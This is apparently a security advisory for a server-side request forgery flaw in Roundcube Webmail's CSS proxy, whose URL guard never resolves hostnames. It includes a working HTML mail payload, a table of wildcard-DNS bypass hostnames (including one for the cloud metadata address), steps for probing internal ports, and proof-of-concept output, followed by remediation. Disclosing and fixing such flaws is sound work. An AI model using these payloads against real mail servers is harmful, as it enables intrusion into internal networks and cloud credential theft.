# Roundcube Webmail: server-side request forgery in the CSS proxy (`modcss`) — `is_local_url()` never resolves the hostname

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Component:** `program/lib/Roundcube/rcube_utils.php` → `rcube_utils::is_local_url()` (the only guard), consumed by `program/actions/mail/index.php` (`washtml_link_callback()`) and `program/actions/utils/modcss.php` (the outbound fetch)
**Vulnerability class:** CWE-918 (Server-Side Request Forgery) — anti-SSRF filter bypass by hostname, with CWE-350 (reliance on reverse DNS name) as the root cause
**Relationship to CVE-2026-75006:** this is the unfixed residue of that advisory. The fix shipped in 1.6.18 / 1.7.3 (`92f85c883`, `8a92380b0`, `9c4099bbf`, `05cc67c6b`) enumerated and closed specific host/address *spellings*; none of them touched the resolution gap described here.
**CVSS 3.1:** **4.7 Medium** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:N/A:N`

---

## 1. Vulnerability principle

Roundcube proxies stylesheets referenced by HTML mail through its own server so the recipient's browser does not leak its address to the sender. The proxy is supposed to refuse URLs that point at the server's own network. The refusal decision is made entirely on the **hostname string**:

```php
$host = parse_url($url, \PHP_URL_HOST);

if (is_string($host)) {
    ...
    if (preg_match('/([0-9a-f.-]+)\.(nip|sslip)\.io$/i', $host, $matches)) {
        ...                       // decode the embedded IP and test it
    }

    if ($address = Factory::parseAddressString($host, $options)) {   // is the host an IP literal?
        $nets = ['0.0.0.0', '127.0.0.0/8', '10.0.0.0/8', '172.16.0.0/12',
                 '192.168.0.0/16', '169.254.0.0/16', '100.64.0.0/10',
                 '::1/128', 'fc00::/7', 'fe80::/10', '::ffff:0:0/96'];
        return self::is_ip_in_range($address, $nets);
    }

    $host = strtolower($host);
    return $host == 'metadata.google.internal'                       // and two literal names
        || preg_match('/^localhost(\.localdomain)?\.?$/', $host);
}

return false;                                                        // "remote -> allow"
```

**There is no DNS resolution anywhere in the function.** Anything that is not an IP literal and not one of the three enumerated names falls through to `return false`, i.e. "remote, go ahead".

Any hostname that resolves to a loopback / RFC1918 / link-local address therefore bypasses the guard. Public wildcard-DNS services supply an unlimited number of such hostnames, and the attacker needs no infrastructure:

| Service | Example hostname | Resolves to |
|---|---|---|
| `traefik.me` | `127.0.0.1.traefik.me`, `127-0-0-1.traefik.me` | the encoded IP |
| `traefik.me` | `169.254.169.254.traefik.me` | the cloud metadata address |
| `lvh.me` | `lvh.me`, `anything.lvh.me` | `127.0.0.1` |
| `localtest.me` | `foo.localtest.me` | `127.0.0.1` |
| `nip.io` / `sslip.io` | `127.0.0.1.nip.io` | **already handled — this class was fixed** |

The previously shipped fixes closed exactly the last row (and three other spellings): `127.0.0.1.nip.io`, `127-0-0-1.nip.io`, `7F000001.nip.io`, `127.0.0.1.` and `::ffff:7f00:1` are all correctly reported local now. The **resolved-hostname** class was never addressed, so `127.0.0.1.traefik.me`, `lvh.me` and `foo.localtest.me` walk straight through.

## 2. Impact

**What the attacker gets**

* **SSRF with an attacker-chosen destination**, issued from the Roundcube host, into addresses the attacker cannot reach directly (loopback, RFC1918, link-local). Verified end to end against a service bound to the Roundcube container's own loopback.
* The destination can be any such address, including the cloud metadata endpoint (`http://169.254.169.254.traefik.me/...`) — the class the previous fixes targeted.
* The response body is returned to the attacker **when it is CSS-shaped**: `is_valid_css()` requires a CSS-ish `Content-Type` (`text/css`, `text/plain`) and the characters `{`, `}`, `:`, and rejects bodies starting with `{` or `<`. Internal plain-text responses containing those characters are disclosed.

**What the attacker does not get**

* No arbitrary file read, no code execution, no authentication bypass.
* Not a fine-grained port scanner: a closed port and a non-CSS-shaped response both come back as `404` from `modcss.php` (measured). The claim is control of the outbound request plus CSS-shaped read-back, nothing more.

## 3. Affected versions

| Version | Status |
|---|---|
| 1.6.0 – 1.6.17 | vulnerable (no anti-SSRF hostname handling, or partial) |
| 1.6.18, 1.6.19 | vulnerable — the shipped fixes closed enumerated spellings only |
| 1.7.0 – 1.7.3 | vulnerable (same) |
| **1.7.4** | **vulnerable** — the resolved-hostname gap is unchanged |
| `master` (`1468016e4`, 2026-10-11) | vulnerable — `is_local_url()` is **byte-identical** to 1.7.4 (`diff` of the function body: no output) |

Behaviour was re-executed on 1.6.17, 1.6.19 and 1.7.4 with identical results. No unreleased fix exists.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:N/A:N   ->  4.7  Medium
```

* `AV:N` / `AC:L` / `PR:N` — the attacker needs no Roundcube account; they only need to send an HTML mail to any account on the server, and the bypass needs no special conditions.
* `UI:R` — the recipient must allow remote content for the message (one click on "Display remote content"), or the deployment must have `$config['show_images'] = 2` ("Always allow"), in which case opening the message is enough.
* `S:C` — the Roundcube host is used to reach other components (loopback services, RFC1918 hosts, cloud metadata) outside its own security scope.
* `C:L` — internal HTTP responses are disclosed to the attacker only when they happen to be CSS-shaped; this is a genuine but narrow disclosure path. `I:N` / `A:N` — the request is a GET; nothing is modified or taken down.

Severity is **Medium**: unauthenticated attacker, but one click is required, the read-back is filtered to CSS-shaped responses, and no code execution, file read or authentication bypass results. A reviewer who credits the full confidentiality gain before the CSS-shape filter would use `C:H` (7.4); one who treats the target as "the server itself" rather than another component would use `S:U` (4.3).

## 5. Preconditions

| # | Condition | Note |
|---|---|---|
| P1 | the attacker can send mail to any Roundcube account | **no Roundcube account is needed** |
| P2 | the recipient opens the HTML message | |
| P3 | remote content is allowed for that message | one click, **or** `$config['show_images'] = 2` (no interaction) |
| P4 | the chosen hostname resolves (for the server) to the internal address | public wildcard-DNS services satisfy this; no attacker infrastructure |
| P5 | no admin rights, no plugin, no non-default code required | |

## 6. Exploitation steps

1. Send the target account an HTML mail whose body contains a stylesheet link to a hostname that resolves to an internal address:

   ```html
   <html><head>
     <link rel="stylesheet" href="http://127.0.0.1.traefik.me:19999/canary.css">
   </head><body>…</body></html>
   ```

2. The victim opens the message and allows remote content (or the deployment has `show_images = 2`, in which case step 3 happens on open).
3. Roundcube rewrites the link into a same-origin proxy URL and the victim's browser fetches it:

   ```
   GET /?_task=utils&_action=modcss&_u=tmp-<md5 of the URL>.css
   ```

4. `modcss.php` performs the GET **from the Roundcube server** to `127.0.0.1:19999` and, if the response is CSS-shaped, returns it to the browser. The attacker now knows the internal service is reachable and reads whatever CSS-shaped content it returned.
5. Replace the port with `:80`, `:8080`, `:9200`, `:22` etc. to probe other internal services; to target the cloud metadata service use `http://169.254.169.254.traefik.me/…`.

## 7. SINK code

The guard that is bypassed — `program/lib/Roundcube/rcube_utils.php:427-470` (1.7.4; byte-identical to `master`):

```php
$host = parse_url($url, \PHP_URL_HOST);

if (is_string($host)) {
    $options = ParseStringFlag::IPV4_MAYBE_NON_DECIMAL | ...;
    $host = trim($host, '[].');

    if (preg_match('/([0-9a-f.-]+)\.(nip|sslip)\.io$/i', $host, $matches)) {
        ...                       // decode the embedded IP and test it
    }

    if ($address = Factory::parseAddressString($host, $options)) {   // only IP literals
        $nets = ['0.0.0.0', '127.0.0.0/8', '10.0.0.0/8', '172.16.0.0/12',
                 '192.168.0.0/16', '169.254.0.0/16', '100.64.0.0/10',
                 '::1/128', 'fc00::/7', 'fe80::/10', '::ffff:0:0/96'];
        return self::is_ip_in_range($address, $nets);
    }

    $host = strtolower($host);
    return $host == 'metadata.google.internal'
        || preg_match('/^localhost(\.localdomain)?\.?$/', $host);
}

return false;                     // no DNS lookup anywhere in this function
```

The outbound request — `program/actions/utils/modcss.php`:

```php
$realurl = $_SESSION['modcssurls'][$url];
if (!preg_match('~^https?://~i', $realurl, $matches)) { ... }   // scheme check only
$client   = rcube::get_instance()->get_http_client(['allow_redirects' => false]);
$response = $client->get($realurl);                            // Guzzle GET, server-side
```

The HTTP client built by `rcube::get_http_client()` applies no private-address filtering of its own, and redirects are disabled, so `is_local_url()` really is the only control in the path. The request originates from the Roundcube host, not from the attacker's machine.

## 8. SOURCE code

`program/actions/mail/index.php:1281-1291` (`washtml_link_callback()`, invoked by the HTML washer on every `<link>` of a message body):

```php
if ($tag == 'link' && preg_match('/^https?:\/\//i', $attrib['href'])
    && !rcube_utils::is_local_url($attrib['href'])) {        // the ONLY guard; bypassed
    $tempurl = 'tmp-' . md5($attrib['href']) . '.css';
    $_SESSION['modcssurls'][$tempurl] = $attrib['href'];
    $attrib['href'] = $rcmail->url(['task' => 'utils', 'action' => 'modcss', 'u' => $tempurl, ...]);
    $content = null;
}
```

The URL is attacker-controlled (it comes from the mail body). The message is rewritten so the recipient's browser fetches the stylesheet from Roundcube:

```html
<link rel="stylesheet" type="text/css"
      href="/?_task=utils&amp;_action=modcss&amp;_u=tmp-808b56e56c23f54c077f7c8a1b8694de.css&amp;_c=message-htmlpart1&amp;_p=v1">
```

## 9. Call stack

```
attacker -> SMTP/IMAP -> victim's INBOX
victim opens the HTML message
  program/actions/mail/show.php  -> message body -> rcube_washtml::wash()
    washtml_link_callback($tag='link', $attrib, …)          program/actions/mail/index.php:1281
      rcube_utils::is_local_url($attrib['href'])            rcube_utils.php:427   -> false (bypass)
      $_SESSION['modcssurls']['tmp-<md5>.css'] = $href      index.php:1287
      <link href> rewritten to /?_task=utils&_action=modcss&_u=tmp-<md5>.css
victim's browser fetches that stylesheet
  program/actions/utils/modcss.php
    $realurl = $_SESSION['modcssurls'][$url]
    $response = rcube::get_http_client(['allow_redirects' => false])->get($realurl)
                                                                  modcss.php  (SINK)
```

(The attacker can also fetch the rewritten URL directly, since it is a plain same-origin GET.)

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Self-contained; requires `requests`. It starts and stops the internal canary listener itself:

* `[main]` — `<link href="http://127.0.0.1.traefik.me:19999/canary.css">`: guard passes, Roundcube rewrites the link, the **server** fetches its own loopback, canary returned.
* `[control]` — the same destination spelled as a literal IP, `http://127.0.0.1:19999/canary.css`: guard blocks, `modcss` 403, zero fetches.
* `[variant]` — `lvh.me` and `localtest.me`, other wildcard-DNS services the guard misses.
* `[always]` — a deployment with `$config['show_images'] = 2`: the victim only has to open the message.

```bash
python3 poc.py --legs main,control
python3 poc.py --legs main,control,variant,always
python3 poc.py --help
```

The destination is bound to `127.0.0.1` **inside** the Roundcube container, so it is unreachable from the attacker's machine — reaching it proves the request was issued by the Roundcube server.

Verified on the official Roundcube 1.7.4 release (sha256-verified tarball, pristine tree) on a real `nginx + php-fpm 8.2 + dovecot + postfix + MariaDB` stack, with a real IMAP mailbox. Internal target: a `php -S` listener bound to `127.0.0.1:19999` inside the Roundcube container, serving `#f31canary { color: red; }`. The oracle is the listener's own access-log hit delta plus the body returned through `modcss`.

```
[2] MAIN: deliver a real HTML mail with <link href="http://127.0.0.1.traefik.me:19999/canary.css">
    [precondition] remote content BLOCKED -> link present=False  rewritten=False
    Roundcube REWROTE the <link> to modcss  = True
    GET modcss _u=tmp-808b56e56c23f54c077f7c8a1b8694de.css -> HTTP 200
    internal-service hits after  = 11   (delta 1)
    response carried canary      = True
    body = '#f31canary { color: red; }'
[3] CONTROL: same message but href="http://127.0.0.1:19999/canary.css" (a literal local IP)
    Roundcube REWROTE the <link> to modcss  = False
    GET modcss -> HTTP 403      internal-service hits delta = 0
[4] VARIANT: other wildcard-DNS services the guard also misses
    http://lvh.me:19999/canary.css               rewritten=True  modcss=200  fetch_delta=1
    http://foo.localtest.me:19999/canary.css     rewritten=True  modcss=200  fetch_delta=1
[5] ZERO-INTERACTION: deployment with $config['show_images'] = 2 ('Always allow')
    show WITHOUT _safe=1 -> link rewritten = True
    modcss HTTP 200   canary=True   fetch_delta=1
    --> no user interaction required: True
```

**Root-cause attribution:** the main leg and the control leg have an **identical destination** (`127.0.0.1:19999`). Only the spelling of the hostname differs — one is allowed, the other blocked (403, zero fetches). The deciding variable is therefore `is_local_url()`'s string test and nothing else.

The guard was also executed directly on the release's own function, with DNS resolved beside it:

```
URL                                        is_local   DNS ->
------------------------------------------------------------------------------
http://127.0.0.1.nip.io/                   TRUE       127.0.0.1        <- fixed (CVE-2026-75006)
http://169.254.169.254.nip.io/             TRUE       169.254.169.254  <- fixed
http://metadata.google.internal/           TRUE       (opaque)
http://localhost/                          TRUE       127.0.0.1
http://127.0.0.1.traefik.me/               false      127.0.0.1        <- BYPASS
http://127-0-0-1.traefik.me/               false      127.0.0.1        <- BYPASS
http://10.0.0.1.traefik.me/                false      10.0.0.1         <- BYPASS
http://192.168.1.1.traefik.me/             false      192.168.1.1      <- BYPASS
http://169.254.169.254.traefik.me/         false      169.254.169.254  <- BYPASS (cloud metadata)
http://lvh.me/                             false      127.0.0.1        <- BYPASS
http://anything.lvh.me/                    false      127.0.0.1        <- BYPASS
http://foo.localtest.me/                   false      127.0.0.1        <- BYPASS
http://example.com/                        false      104.20.23.154    <- control (genuinely remote)
```

Identical results on 1.6.17, 1.6.19 and 1.7.4 (three separate containers).

The destination really is unreachable to the attacker, so this is a genuine boundary crossing:

```
inside the container : ss -ltn               -> LISTEN 127.0.0.1:19999   (loopback only)
attacker (host)      : curl 127.0.0.1:19999  -> exit 7 (connection refused)
attacker (host)      : curl 127.0.0.1:8082   -> HTTP 200 (the published nginx, for contrast)
the Roundcube server : curl 127.0.0.1:19999  -> HTTP 200
```

Coarse-oracle measurement (do not over-read the read-back):

```
open loopback + css-shaped      -> HTTP 200  len=26
internal nginx (HTML, not css)  -> HTTP 404  len=35
closed loopback port            -> HTTP 404  len=35
mariaDB port (non-HTTP)         -> HTTP 404  len=35
```

## 11. Remediation

1. **Resolve before deciding.** `is_local_url()` must resolve the hostname and run every resulting A/AAAA address through the existing `is_ip_in_range()` check, instead of testing the hostname string. This makes the whole class fail closed — every wildcard-DNS service, every attacker-owned domain — instead of enumerating spellings one at a time.
2. **Close the TOCTOU window.** Checking a name and then letting another library connect by name re-resolves it (DNS rebinding). Resolve once and connect to the pinned address, or connect to the IP with an explicit `Host` header. Otherwise step 1 can still be raced.
3. Keep the explicit `nip.io` / `sslip.io` decoding — it is cheap and still correct.
4. **Defence in depth:** apply the same address check when constructing the HTTP client used by `modcss.php` (and anywhere else Guzzle fetches a user-influenced URL), not only in the `washtml` callback. The current design has exactly one chokepoint; the same mistake in a second fetcher would silently reopen the hole.
5. **Deployment hardening:** egress-firewall the web tier so it cannot reach the metadata service or the management network, and block outbound HTTP to the mail tier's own loopback.

## 12. Honest boundaries

* Verified: the **outbound request** and the **CSS-shaped read-back**. Not claimed: memory disclosure, credential theft or arbitrary file read. `is_valid_css()` genuinely limits what comes back, and the reachability oracle is coarse. This is why `C:L` is used.
* The cloud-metadata row (`169.254.169.254.traefik.me`) is proven at the level of *the guard passes and DNS resolves to the link-local metadata address*; no real metadata service was available in the lab, so no retrieved credentials are claimed.
* `anything.localhost` is **not** counted as a vector: the resolver in the test containers returns NXDOMAIN for it (RFC 6761 says it should map to loopback). On a resolver implementing that, it would be the same class — not verified here.
* `*.vcap.me` is **not** counted either: in this environment it resolves to a public address (`103.224.182.214`).
* The `show_images = 2` zero-interaction variant was verified by changing that single configuration value in the lab and restoring it afterwards; the default (`0`) requires the one click that `UI:R` accounts for.
* The fix in §11 was validated as a standalone function (release function vs. a DNS-resolving variant), not applied to the release tree as a patch.
